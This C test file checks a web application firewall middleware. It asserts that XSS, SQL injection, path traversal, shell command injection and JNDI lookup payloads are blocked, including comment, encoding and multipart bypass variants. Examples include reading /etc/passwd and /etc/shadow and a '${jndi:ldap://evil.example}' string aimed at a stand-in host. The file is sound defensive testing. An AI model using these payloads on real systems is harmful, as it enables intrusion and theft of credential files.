#include <cwist/sys/app/waf.h>
#include <cwist/net/http/http.h>
#include <cwist/core/mem/alloc.h>
#include <assert.h>
#include <stdio.h>
#include <string.h>

static int called;
static void next(cwist_http_request *req, cwist_http_response *res) {
    (void)req;
    (void)res;
    ++called;
}

static void test_signatures_are_rejected(void) {
    const char *bad[] = {"<ScRiPt>alert(1)</script>", "UNION SELECT password", "x' OR 1=1 --",
                         "javascript:alert(1)"};
    for (size_t i = 0; i < sizeof(bad) / sizeof(bad[0]); ++i)
        assert(!cwist_waf_is_safe(bad[i], strlen(bad[i])));
    assert(cwist_waf_is_safe("search=flowers&sort=price", strlen("search=flowers&sort=price")));
    assert(cwist_waf_is_safe("*/*", 3));
    assert(cwist_waf_is_safe("2026--report", 12));
}

static void check_request(cwist_http_request *req, bool expected_safe) {
    cwist_middleware_func waf = cwist_mw_waf_lite();
    cwist_http_response *res = cwist_http_response_create();
    assert(res != NULL);
    called = 0;
    waf(req, res, next);
    assert((called == 1) == expected_safe);
    if (!expected_safe) assert(res->status_code == CWIST_HTTP_BAD_REQUEST);
    cwist_http_response_destroy(res);
    cwist_http_request_destroy(req);
}

static void test_middleware_rejects_and_allows(void) {
    cwist_http_request *req = cwist_http_request_create();
    cwist_sstring_assign(req->body, "q=<script>alert(1)</script>");
    check_request(req, false);

    req = cwist_http_request_create();
    cwist_sstring_assign(req->body, "name=Jane+Doe");
    check_request(req, true);

    req = cwist_http_request_create();
    cwist_sstring_assign(req->path, "/%3Cscript%3Ealert(1)%3C/script%3E");
    check_request(req, false);

    req = cwist_http_request_create();
    cwist_sstring_assign(req->query, "q=1+union+select+password");
    check_request(req, false);

    req = cwist_http_request_create();
    cwist_sstring_assign(req->query, "q=1%20union%20select%20password");
    check_request(req, false);

    req = cwist_http_request_create();
    cwist_sstring_assign(req->body, "q=1%20union%20select%20password");
    cwist_http_header_add(&req->headers, "Content-Type", "application/x-www-form-urlencoded");
    check_request(req, false);

    req = cwist_http_request_create();
    cwist_sstring_assign(req->path, "/2026--report");
    cwist_sstring_assign(req->query, "q=ordinary");
    cwist_sstring_assign(req->body, "body { --foreground: #fff; }");
    cwist_http_header_add(&req->headers, "Accept", "text/html,application/xhtml+xml,*/*;q=0.8");
    check_request(req, true);
}

static void check_body(const char *content_type, const char *body, bool expected_safe) {
    cwist_http_request *req = cwist_http_request_create();
    assert(req != NULL);
    cwist_sstring_assign(req->body, body);
    if (content_type) cwist_http_header_add(&req->headers, "Content-Type", content_type);
    check_request(req, expected_safe);
}

/* #1509: JSON escapes, unlisted content types and whitespace/comment variants
 * used to slip past the signatures. */
static void test_bypass_variants(void) {
    const char *bad[] = {"1 union  select password", "1 union/**/select password",
                         "1 UNION\tSELECT password", "1 union\r\n select x",
                         "1 union/* c */ /**/select x", "1 union/*!50000select*/ x",
                         "'or 1=1--", "x' OR '1'='1", "x'   or   '1'='1",
                         "1 UNION ALL SELECT x"};
    for (size_t i = 0; i < sizeof(bad) / sizeof(bad[0]); ++i) {
        if (cwist_waf_is_safe(bad[i], strlen(bad[i]))) {
            fprintf(stderr, "not rejected: %s\n", bad[i]);
            assert(0);
        }
    }
    const char *good[] = {"plain   text with   spaces", "a/b/c", "price: 3 / 4",
                          "color 1 = 1", "/* just a comment */", "Bob's order"};
    for (size_t i = 0; i < sizeof(good) / sizeof(good[0]); ++i) {
        if (!cwist_waf_is_safe(good[i], strlen(good[i]))) {
            fprintf(stderr, "false positive: %s\n", good[i]);
            assert(0);
        }
    }

    check_body("application/json", "{\"q\":\"<script>alert(1)</script>\"}", false);
    check_body("application/json", "{\"q\":\"\\u003cscript>alert(1)\\u003c/script>\"}", false);
    check_body("application/json", "{\"q\":\"\\u003CSCRIPT>\"}", false);
    check_body("application/json", "{\"q\":\"1 union\\u0020select 2\"}", false);
    check_body("application/json", "{\"q\":\"a\\nb \\u00e9 \\\"quoted\\\"\"}", true);
    /* An escaped backslash followed by "u003c" decodes to text, not '<'. */
    check_body("application/json", "{\"q\":\"\\\\u003cscript\"}", true);
    check_body("application/x-json", "{\"q\":\"<script>alert(1)</script>\"}", false);
    check_body("application/yaml", "q: <script>alert(1)</script>", false);
    check_body("application/csp-report", "{\"x\":\"\\u003cscript\"}", false);
    check_body("text/plain", "1 union  select password", false);
    check_body("text/plain", "1 union/**/select password", false);
    check_body("text/plain", "x' OR '1'='1", false);
    /* Opaque binary types are still passed unscanned. */
    check_body("application/octet-stream", "<script>", true);
    check_body("image/png", "<script>", true);
    check_body("application/vnd.api+json", "{\"q\":\"<script>\"}", false);
    /* #1700: unclosed and closed SQL block comments must not hide payloads
     * or control bytes from scanning. */
    const char *comment_bad[] = {
        "/* <script>alert(1)</script>",
        "/* <script>alert(1)</script> */",
        "/* comment union select password",
        "/* safe */ <script>alert(1)</script>",
    };
    for (size_t i = 0; i < sizeof(comment_bad) / sizeof(comment_bad[0]); ++i) {
        if (cwist_waf_is_safe(comment_bad[i], strlen(comment_bad[i]))) {
            fprintf(stderr, "comment bypass not rejected: %s\n", comment_bad[i]);
            assert(0);
        }
    }
    static const char comment_ctrl[] = "/* \x01 */";
    assert(!cwist_waf_is_safe(comment_ctrl, sizeof(comment_ctrl) - 1));
    assert(cwist_waf_is_safe("/* just a comment */", 20));
    assert(cwist_waf_is_safe("*/*", 3));

    /* #1700: multipart field with empty filename must still be scanned when
     * its content type is text or omitted. */
    check_body("multipart/form-data; boundary=B",
               "--B\r\n"
               "Content-Disposition: form-data; name=\"q\"; filename=\"\"\r\n"
               "Content-Type: text/plain\r\n\r\n"
               "<script>alert(1)</script>\r\n--B--\r\n",
               false);
    check_body("multipart/form-data; boundary=B",
               "--B\r\n"
               "Content-Disposition: form-data; name=\"q\"; filename=\"\"\r\n\r\n"
               "1 union select password\r\n--B--\r\n",
               false);
    check_body("multipart/form-data; boundary=B",
               "--B\r\n"
               "Content-Disposition: form-data; name=\"q\"; filename=\"\"\r\n"
               "Content-Type: text/plain\r\n\r\n"
               "ordinary field value\r\n--B--\r\n",
               true);
}

static void test_html_escape(void) {
    char *escaped = cwist_sanitize_html("<a href='x'>&\"");
    assert(escaped && strcmp(escaped, "&lt;a href=&#39;x&#39;&gt;&amp;&quot;") == 0);
    cwist_free(escaped);
}

static void test_expanded_signatures_and_headers(void) {
    const char *bad[] = {
        "<img src=x onerror=alert(1)>",
        "<body OnLoad=evil()>",
        "../../etc/passwd",
        "..\\windows\\win.ini",
        "foo;cat /etc/passwd",
        "$(whoami)",
        "`cat /etc/shadow`",
        "`id`",
        "{{7*7}}",
        "${jndi:ldap://evil.example/a}",
    };
    for (size_t i = 0; i < sizeof(bad) / sizeof(bad[0]); ++i) {
        if (cwist_waf_is_safe(bad[i], strlen(bad[i]))) {
            fprintf(stderr, "expanded signature not rejected: %s\n", bad[i]);
            assert(0);
        }
    }

    const char *benign[] = {
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0",
        "https://example.com/docs/page?lang=en&tab=1",
        "203.0.113.195, 70.41.3.18",
        "use `variable` in markdown",
        "body { color: #333; }",
    };
    for (size_t i = 0; i < sizeof(benign) / sizeof(benign[0]); ++i) {
        if (!cwist_waf_is_safe(benign[i], strlen(benign[i]))) {
            fprintf(stderr, "expanded signature false positive: %s\n", benign[i]);
            assert(0);
        }
    }

    /* Inspect User-Agent, Referer, X-Forwarded-For headers */
    cwist_http_request *req = cwist_http_request_create();
    cwist_http_header_add(&req->headers, "User-Agent", "${jndi:ldap://evil.example}");
    check_request(req, false);

    req = cwist_http_request_create();
    cwist_http_header_add(&req->headers, "Referer", "https://example.com/?x=<script>alert(1)</script>");
    check_request(req, false);

    req = cwist_http_request_create();
    cwist_http_header_add(&req->headers, "X-Forwarded-For", "1.2.3.4;cat /etc/passwd");
    check_request(req, false);

    req = cwist_http_request_create();
    cwist_http_header_add(&req->headers, "User-Agent",
                          "Mozilla/5.0 (X11; Linux x86_64) Chrome/120.0.0.0");
    cwist_http_header_add(&req->headers, "Referer", "https://example.com/search?q=books");
    cwist_http_header_add(&req->headers, "X-Forwarded-For", "203.0.113.10, 10.0.0.1");
    check_request(req, true);
}

static void test_custom_rules_and_audit_mode(void) {
    /* Invalid rules rejected */
    assert(cwist_waf_add_rule(NULL) == -1);
    assert(cwist_waf_add_rule("") == -1);
    assert(cwist_waf_add_rule("bad\x01rule") == -1);

    /* Custom rule blocks case-insensitively and is idempotent */
    assert(cwist_waf_is_safe("custom-marker-999", 17));
    assert(cwist_waf_add_rule("Custom-Marker-999") == 0);
    assert(cwist_waf_add_rule("custom-marker-999") == 0);
    assert(!cwist_waf_is_safe("prefix CUSTOM-MARKER-999 suffix", 31));

    cwist_http_request *req = cwist_http_request_create();
    cwist_sstring_assign(req->query, "x=custom-marker-999");
    check_request(req, false);

    /* Audit mode logs/marks instead of blocking */
    cwist_waf_set_audit_mode(true);
    cwist_middleware_func waf = cwist_mw_waf_lite();
    req = cwist_http_request_create();
    cwist_http_response *res = cwist_http_response_create();
    cwist_sstring_assign(req->path, "/search");
    cwist_sstring_assign(req->query, "q=<script>alert(1)</script>");
    called = 0;
    waf(req, res, next);
    assert(called == 1);
    assert(res->status_code != CWIST_HTTP_BAD_REQUEST);
    const char *audit = cwist_http_header_get(res->headers, "X-WAF-Audit");
    assert(audit && strcmp(audit, "flagged") == 0);
    cwist_http_response_destroy(res);
    cwist_http_request_destroy(req);

    /* Disable audit mode restores blocking */
    cwist_waf_set_audit_mode(false);
    req = cwist_http_request_create();
    cwist_sstring_assign(req->query, "q=<script>alert(1)</script>");
    check_request(req, false);
}

static void test_r10_multipart_and_content_type_hardening(void) {
    /* #1913-1: non-empty filename must still be scanned when part Content-Type
     * is omitted (defaults to text/plain per RFC 7578) or is text/structured. */
    check_body("multipart/form-data; boundary=B",
               "--B\r\n"
               "Content-Disposition: form-data; name=\"q\"; filename=\"note.txt\"\r\n\r\n"
               "<script>alert(1)</script>\r\n--B--\r\n",
               false);
    check_body("multipart/form-data; boundary=B",
               "--B\r\n"
               "Content-Disposition: form-data; name=\"q\"; filename=\"page.html\"\r\n"
               "Content-Type: text/html\r\n\r\n"
               "<script>alert(1)</script>\r\n--B--\r\n",
               false);
    check_body("multipart/form-data; boundary=B",
               "--B\r\n"
               "Content-Disposition: form-data; name=\"q\"; filename=\"icon.svg\"\r\n"
               "Content-Type: image/svg+xml\r\n\r\n"
               "<svg><script>alert(1)</script></svg>\r\n--B--\r\n",
               false);
    check_body("multipart/form-data; boundary=B",
               "--B\r\n"
               "Content-Disposition: form-data; name=\"q\"; filename=\"data.json\"\r\n"
               "Content-Type: application/json\r\n\r\n"
               "{\"x\":\"\\u003cscript>\"}\r\n--B--\r\n",
               false);
    /* Benign text upload and opaque binary upload remain allowed. */
    check_body("multipart/form-data; boundary=B",
               "--B\r\n"
               "Content-Disposition: form-data; name=\"q\"; filename=\"note.txt\"\r\n"
               "Content-Type: text/plain\r\n\r\n"
               "ordinary file text\r\n--B--\r\n",
               true);
    check_body("multipart/form-data; boundary=B",
               "--B\r\n"
               "Content-Disposition: form-data; name=\"img\"; filename=\"a.png\"\r\n"
               "Content-Type: image/png\r\n\r\n"
               "<script>binary</script>\r\n--B--\r\n",
               true);

    /* #1913-2: leading OWS in Content-Type, duplicate Content-Type headers, and
     * Content-Type / decoder mismatches must not bypass WAF inspection. */
    check_body(" \tapplication/x-www-form-urlencoded", "q=1%20union%20select%20password", false);
    check_body("  multipart/form-data; boundary=B",
               "--B\r\n"
               "Content-Disposition: form-data; name=\"q\"\r\n\r\n"
               "<script>alert(1)</script>\r\n--B--\r\n",
               false);
    check_body("application/x-www-form-urlencoded", "{\"q\":\"\\u003cscript>alert(1)\"}", false);
    check_body("application/x-www-form-urlencoded", "q=%5Cu003cscript>", false);
    check_body("text/plain", "q=%3Cscript%3Ealert(1)%3C/script%3E", false);
    check_body("text/plain", "q=1+union+select+password", false);
    check_body("text/plain", "discount 50% off for Jane+Doe", true);

    cwist_http_request *dup = cwist_http_request_create();
    assert(dup != NULL);
    cwist_sstring_assign(dup->body, "{\"ok\":true}");
    cwist_http_header_add(&dup->headers, "Content-Type", "application/octet-stream");
    cwist_http_header_add(&dup->headers, "Content-Type", "application/json");
    check_request(dup, false);
}

int main(void) {
    test_signatures_are_rejected();
    test_middleware_rejects_and_allows();
    test_bypass_variants();
    test_html_escape();
    test_expanded_signatures_and_headers();
    test_custom_rules_and_audit_mode();
    test_r10_multipart_and_content_type_hardening();
    puts("All WAF tests passed.");
}
